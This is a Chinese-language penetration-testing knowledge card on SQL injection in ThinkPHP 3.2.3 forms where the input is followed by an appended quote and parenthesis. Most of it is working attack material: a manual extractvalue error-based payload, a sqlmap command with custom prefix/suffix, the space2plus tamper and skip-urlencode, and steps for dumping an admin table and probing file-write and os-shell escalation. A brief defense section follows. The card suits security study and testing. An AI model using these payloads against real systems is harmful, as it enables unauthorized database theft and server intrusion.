---
id: web-generic-sqli-appended-quote-closure-sqlmap-skip-urlencode
title: 注入点尾部被追加引号括号的闭合与 sqlmap 适配：--prefix/--suffix 补闭合，space2plus + --skip-urlencode 保载荷原样
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-appended-quote-closure-sqlmap-prefix-suffix-skip-urlencode
tags:
- sqli
- mysql
- error-based
- closure
- sqlmap
- tamper
- skip-urlencode
- thinkphp
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V972
  verified_at: '2026-11-20T16:26:18+08:00'
  notes: 已核对原文图 04/05（报错 SQL title='1'' ) ORDER BY、手工 payload 回显 ~mywnshd.com~）、图 06/07/08/09/10（priv、os-shell UDF 失败、secure_file_priv、outfile 未落地、cz_admin 表）。已修正两处表述：(1) 后缀 --(' 在 MySQL 中不是注释，本机 MySQL 8.2 实测其与模板追加的 ' 组成 --('' ) 按 - -('') 解析才合法（原卡“注释掉尾部”改为准确描述）；(2) 步骤 4 改为“列出数据库用户及权限，含 root@localhost 的 FILE/SUPER，原文未确认注入账号即 root”，并注明 os-shell/outfile/file-write 均被护卫神拦截。sqlmap 命令与 space2plus/skip-urlencode 用法与原文一致。
url: /docs/web/generic/sqli/web-generic-sqli-appended-quote-closure-sqlmap-skip-urlencode/
draft: false
kb_aliases:
- 尾部追加单引号闭合
- --prefix --suffix 手注闭合
- skip-urlencode 空格编码失效
- space2plus 注入
- ThinkPHP 报错注入闭合
- account=1') 闭合
---

## 一句话结论

当参数被拼进 `(pid='..' and title='<INPUT>' ) ORDER BY ...` 这类输入之后还有固定尾巴的表达式时，常规注入 payload 常因闭合不全而无回显；先按报错页给出的完整 SQL 手工补 `')` 闭合、用后缀 `--('` 与模板追加的 `' )` 拼成合法表达式（MySQL 中 `--(` 并非注释），再给 sqlmap 指定 `--prefix "')" --suffix "--('"`，并用 `--tamper=space2plus --skip-urlencode` 防止空格被 URL 编码成 `%20` 破坏载荷，即可正常取数据。

## 原理

- ThinkPHP 3.2.3 的报错页会打印完整 SQL：参数被包成 `title='<INPUT>' ) ORDER BY ...`，即输入之后还有一个单引号与右括号。只发 `1'` 会出现语法错误（证明单引号进入了 SQL），但要让 `and` 子句被执行，必须同时闭合字符串与括号，写成 `1') and ...`。
- 输入闭合后仍残留模板尾部 `' ) ORDER BY ...`。本例后缀 `--('` 在 MySQL 中并不是注释（`--` 后必须跟空白才构成注释），它与模板追加的 `'` 拼成 `--('' )`，被解析为 `- -('')` 双重负号并与外层括号配平，语句因此合法；手工 payload 为 `1') and (extractvalue(1,concat(0x7e,(select database()),0x7e)))--('`，报错回显 `~库名~`。不同模板的尾部不同，后缀要按报错页的实际拼接调整。
- sqlmap 自动探测边界对这种"输入后还有追加字符"的上下文容易失败，需要 `--prefix/--suffix` 手工给出前后缀。
- sqlmap 默认会 URL 编码载荷（空格成 `%20` 等），原文环境里编码后的载荷不生效（应用/WAF 未按预期还原编码，原文未进一步定位）；`--tamper=space2plus` 把空格替换为 `+`（表单解析时 `+` 还原为空格），`--skip-urlencode` 阻止 sqlmap 再把载荷整体编码，两者配合载荷才原样到达数据库。

## 触发条件

- 注入参数位于带固定前后缀的表达式中（如括号内、`LIKE` 内、ORDER BY 之前），单引号能触发报错但常规 payload 无回显；
- 应用回显数据库报错（错误页含完整 SQL 则更利于确定闭合）；
- 服务端对请求体不做 URL 解码或 WAF 不还原编码，导致 sqlmap 默认编码失效。

## 利用步骤

1. 在查询功能参数（本例为 account）加单引号，触发数据库报错并观察完整 SQL，确认 `title='<INPUT>' )` 的拼接结构与尾部追加字符；
2. 手工构造 `1') and (extractvalue(1,concat(0x7e,(select database()),0x7e)))--('`，用 XPATH 报错确认闭合正确并读到库名；
3. 把请求保存为文件，用 sqlmap 指定前缀、后缀与编码策略：

```
python2 sqlmap.py -r 1.txt --prefix "')" --suffix "--('" --level 3 --tamper=space2plus --skip-urlencode
```

4. 跑出管理员表（本例 cz_admin）并列出数据库用户及权限（输出含 `root@localhost` 的 FILE/SUPER 等，原文未确认注入连接所用账号即为 root），再评估写文件或提权路径（原文中 os-shell/INTO OUTFILE/--file-write 均被护卫神环境拦截）。

## PoC

手工验证闭合与报错注入（POST 表单体）：

```
account=1') and (extractvalue(1,concat(0x7e,(select database()),0x7e)))--('&activity=39&page=1
```

sqlmap 适配命令见利用步骤第 3 步；若目标不回报错，可把 `extractvalue` 换成布尔/时间盲注条件并用同样前后缀。

## 变体与关联

- 闭合符未知时先做布尔差分判定是否为 `')`：见 web-generic-sqli-boolean-blind-parenthesis-closure-discovery；
- ASP.NET 报表参数只需 `--prefix="')"` 的场景：见 web-generic-sqli-aspnet-webforms-report-txtwhere-mssql；
- UNION/LIKE 上下文需要自定义前后缀：见 web-generic-sqli-weaver-ecology-cnvd-2023-12632-mssql-triple-encode；
- tamper 链组合与 WAF 绕过：见 web-generic-sqli-sqlmap-tamper-chain-waf-bypass。

## 检测与防御

- 使用参数化查询消除拼接；关闭生产环境详细报错，避免完整 SQL 与绝对路径泄露；
- WAF/日志监控畸形参数（`')`、`--(`、extractvalue/updatexml 等报错注入函数）与 sqlmap 特征；
- 数据库账号最小权限，撤销应用账号的 FILE、SUPER 等权限并收紧 secure_file_priv。
